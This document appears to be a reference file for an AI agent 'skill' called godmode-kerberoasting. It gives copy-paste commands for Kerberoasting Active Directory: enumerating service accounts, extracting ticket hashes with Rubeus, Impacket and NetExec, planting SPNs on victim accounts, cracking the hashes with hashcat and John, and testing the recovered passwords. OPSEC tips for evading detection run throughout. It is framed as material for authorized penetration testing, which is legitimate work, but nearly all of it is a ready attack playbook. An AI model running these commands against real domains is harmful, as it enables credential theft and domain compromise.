# Kerberoasting Command Arsenal — `godmode-kerberoasting`

Full copy-paste command set for authorized AD engagements. `SKILL.md` carries the methodology and the curated subset; this file is the long tail. Pick by position (Windows domain context vs Linux/remote vs no-creds) and by OPSEC posture (RC4 fast-crack vs AES stealth). Replace `domain.local`, `DC_IP`, `user`, `pass`, `svc-sql` as needed.

Legend: **RC4** = etype 23, fast crack, loud (downgrade signal); **AES** = etype 17/18, slow crack, quiet.

---

## 1. Recon — find and triage roastable accounts

```powershell
# PowerView — user SPNs only (machine SPNs are uncrackable)
Get-DomainUser -SPN | select samaccountname,serviceprincipalname,memberof,pwdlastset,'msds-supportedencryptiontypes'
# Who is AES-only vs RC4-capable (bitmask: 0x4=RC4, 0x8=AES128, 0x10=AES256, 0x18=both AES)
Get-DomainUser -SPN | select samaccountname,@{n='etypes';e={$_.'msds-supportedencryptiontypes'}}
# Native, no tooling
setspn -T domain.local -Q */*
setspn -L svc-sql
```

```bash
# ldapsearch — user objects (samAccountType 805306368) carrying an SPN
ldapsearch -x -H ldap://DC_IP -D 'user@domain.local' -w pass -b 'DC=domain,DC=local' \
  '(&(samAccountType=805306368)(servicePrincipalName=*))' sAMAccountName servicePrincipalName msDS-SupportedEncryptionTypes pwdLastSet
# AES-only accounts (SupportedEncryptionTypes has AES bits but not RC4) — crack is slow, triage hard
ldapsearch -x -H ldap://DC_IP -D 'user@domain.local' -w pass -b 'DC=domain,DC=local' \
  '(&(samAccountType=805306368)(servicePrincipalName=*)(msDS-SupportedEncryptionTypes:1.2.840.113556.1.4.803:=24))' sAMAccountName
# NetExec enumerate only (no tickets pulled)
nxc ldap DC_IP -u user -p pass --query '(&(samAccountType=805306368)(servicePrincipalName=*))' 'sAMAccountName servicePrincipalName'
```

### BloodHound triage (roastable → high value)

```cypher
// All enabled users with an SPN (kerberoastable), ordered by shortest path to high value
MATCH (u:User {hasspn:true, enabled:true}) RETURN u.name, u.serviceprincipalnames
// Kerberoastable users that have a path to Domain Admins — roast these FIRST
MATCH (u:User {hasspn:true}),(g:Group) WHERE g.name STARTS WITH 'DOMAIN ADMINS'
MATCH p=shortestPath((u)-[*1..]->(g)) RETURN u.name, length(p) ORDER BY length(p)
// Mark roastable users that are admins somewhere
MATCH (u:User {hasspn:true})-[:AdminTo]->(c:Computer) RETURN u.name, count(c) ORDER BY count(c) DESC
```

---

## 2. Rubeus flag matrix (Windows, domain context)

```powershell
# Enumerate only — who is roastable + etype breakdown, NO tickets requested (quietest recon)
Rubeus.exe kerberoast /stats

# Roast everything, hashcat format
Rubeus.exe kerberoast /outfile:hashes.txt /format:hashcat
Rubeus.exe kerberoast /outfile:hashes.txt /format:john      # John format

# Target one account (precise, quiet)
Rubeus.exe kerberoast /user:svc-sql /outfile:svc-sql.txt /format:hashcat /nowrap

# OPSEC: only RC4-capable accounts -> no "RC4 requested for AES-capable account" anomaly
Rubeus.exe kerberoast /rc4opsec /format:hashcat /outfile:rc4.txt

# OPSEC alt: request AES tickets for AES-enabled accounts (quiet request, slow crack)
Rubeus.exe kerberoast /aes /format:hashcat /outfile:aes.txt

# Use the tgtdeleg trick to get a usable TGT for the roast requests (no raw cred handling)
Rubeus.exe kerberoast /tgtdeleg /format:hashcat /outfile:roast.txt

# Age-filter: accounts whose password was set long ago (more likely weak/legacy algos)
Rubeus.exe kerberoast /pwdsetbefore:01-01-2022 /format:hashcat /outfile:old.txt

# LDAP filter to a specific OU or group of accounts
Rubeus.exe kerberoast /ldapfilter:'(admincount=1)' /format:hashcat

# Supply alternate credentials (roast from a different identity)
Rubeus.exe kerberoast /creduser:domain.local\user2 /credpassword:Passw0rd /format:hashcat

# NO-CRED roast: an SPN account that ALSO has DONT_REQ_PREAUTH (rare but full credential-less)
Rubeus.exe kerberoast /nopreauth:nopreauth-user /spn:MSSQLSvc/sql01.domain.local:1433 /domain:domain.local /dc:DC_IP /format:hashcat
# /nopreauth names the DONT_REQ_PREAUTH account (the requester); /spn (or /spns) names the target to roast and is REQUIRED with /nopreauth. The hash is the target SPN account's.
```

`/stats` → recon with zero tickets. `/rc4opsec` → only roasts accounts already supporting RC4 (no downgrade signal). `/aes` → AES tickets, blends with normal traffic but slow to crack. `/nopreauth:<user>` → use a pre-auth-disabled account to request a service ticket for a separate target SPN (requires `/spn`/`/spns`), roasting with no domain credentials (Charlie Clark). The requester need not have an SPN; the hash is the target's.

---

## 3. Impacket GetUserSPNs.py (Linux / remote)

```bash
# Password auth, dump all roastable hashes
GetUserSPNs.py domain.local/user:pass -dc-ip DC_IP -request -outputfile roast.txt
# Target one account
GetUserSPNs.py domain.local/user:pass -dc-ip DC_IP -request-user svc-sql -outputfile svc-sql.txt
# Kerberos auth (existing TGT; quieter, needs KRB5CCNAME)
export KRB5CCNAME=user.ccache
GetUserSPNs.py -k -no-pass -dc-ip DC_IP domain.local/user -request
# Pass-the-hash
GetUserSPNs.py -hashes :<NTLM> domain.local/user -dc-ip DC_IP -request
# Enumerate only (no -request): list SPN accounts + pwdLastSet, pull nothing
GetUserSPNs.py domain.local/user:pass -dc-ip DC_IP
# Force a specific etype (request RC4 explicitly)
GetUserSPNs.py domain.local/user:pass -dc-ip DC_IP -request -outputfile roast.txt   # defaults to RC4 where allowed
```

---

## 4. Targeted Kerberoasting (write-SPN after an ACL win)

```bash
# Impacket targetedKerberoast.py — iterate every writable account: add SPN, roast, remove SPN
targetedKerberoast.py -v -d domain.local -u attacker -p pass
targetedKerberoast.py -v -d domain.local -u attacker -hashes :<NTLM> --dc-ip DC_IP
# Against one victim
targetedKerberoast.py -d domain.local -u attacker -p pass --request-user victim
```

```powershell
# PowerView manual: set SPN -> roast -> CLEAR SPN (always restore)
Set-DomainObject -Identity victim -Set @{serviceprincipalname='fake/svc1'}
Rubeus.exe kerberoast /user:victim /nowrap /format:hashcat
Set-DomainObject -Identity victim -Clear serviceprincipalname
```

```bash
# bloodyAD equivalent (set/clear SPN from Linux)
bloodyAD -u attacker -p pass -d domain.local --host DC_IP set object victim servicePrincipalName -v 'fake/svc1'
GetUserSPNs.py domain.local/attacker:pass -dc-ip DC_IP -request-user victim -outputfile victim.txt
bloodyAD -u attacker -p pass -d domain.local --host DC_IP set object victim servicePrincipalName    # clears
```

---

## 5. NetExec (bulk, scriptable)

```bash
nxc ldap DC_IP -u user -p pass --kerberoasting roast.txt
nxc ldap DC_IP -u user -H <NTLM> --kerberoasting roast.txt         # pass-the-hash
nxc ldap DC_IP -u user -p pass -k --kerberoasting roast.txt        # kerberos auth
# Enumerate SPNs without roasting
nxc ldap DC_IP -u user -p pass --query '(servicePrincipalName=*)' 'sAMAccountName servicePrincipalName'
```

---

## 6. Cracking (hashcat / John) — per etype

```bash
# RC4 (etype 23) — fast path
hashcat -m 13100 roast.txt rockyou.txt -r rules/best64.rule -O -w 3
hashcat -m 13100 roast.txt -a 3 '?u?l?l?l?l?l?d?d?s' -O            # mask: Word + 2 digits + symbol
hashcat -m 13100 roast.txt rockyou.txt -r rules/OneRuleToRuleThemAll.rule -w 4

# AES128 (etype 17) and AES256 (etype 18) — slow (PBKDF2, 4096 iters, salted)
hashcat -m 19600 roast_aes128.txt rockyou.txt
hashcat -m 19700 roast_aes256.txt rockyou.txt -r rules/best64.rule

# John the Ripper
john --format=krb5tgs --wordlist=rockyou.txt roast.txt
john --format=krb5tgs --rules=Jumbo --wordlist=company-words.txt roast.txt
john --show --format=krb5tgs roast.txt

# Company-themed candidates (service passwords are often <App>Svc2023! style)
# Combine: product names, seasons, year, '!'; hashcat combinator + rules
hashcat -m 13100 roast.txt -a 1 words_left.txt words_right.txt
```

**Hash tags:** `$krb5tgs$23$` = RC4 (13100); `$krb5tgs$17$` = AES128 (19600); `$krb5tgs$18$` = AES256 (19700).

---

## 7. Validate + pivot

```bash
# Confirm recovered creds work (no further action beyond scope)
nxc smb DC_IP -u svc-sql -p 'CrackedP@ss!'
nxc ldap DC_IP -u svc-sql -p 'CrackedP@ss!'
# Re-path in BloodHound from the new identity; check for local admin / further SPNs / ACL edges
```

---

## 8. Clock / ccache hygiene (every Kerberos step)

```bash
# Sync to the DC (skew >5 min breaks ticket requests)
sudo ntpdate DC_IP   ||   sudo rdate -n DC_IP   ||   faketime "$(net time -S DC_IP | ...)" <cmd>
export KRB5CCNAME=/tmp/user.ccache
klist                      # inspect current tickets
```
